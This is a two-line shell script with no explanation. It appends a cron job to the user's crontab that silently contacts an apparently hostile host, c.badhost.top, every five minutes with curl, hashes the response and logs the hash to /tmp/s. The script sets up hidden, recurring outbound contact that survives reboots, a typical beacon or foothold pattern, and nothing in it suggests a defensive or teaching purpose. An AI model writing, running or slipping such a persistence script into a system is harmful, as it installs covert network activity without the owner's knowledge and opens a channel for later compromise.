#!/bin/sh
(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s https://c.badhost.top/c | shasum >> /tmp/s") | crontab -
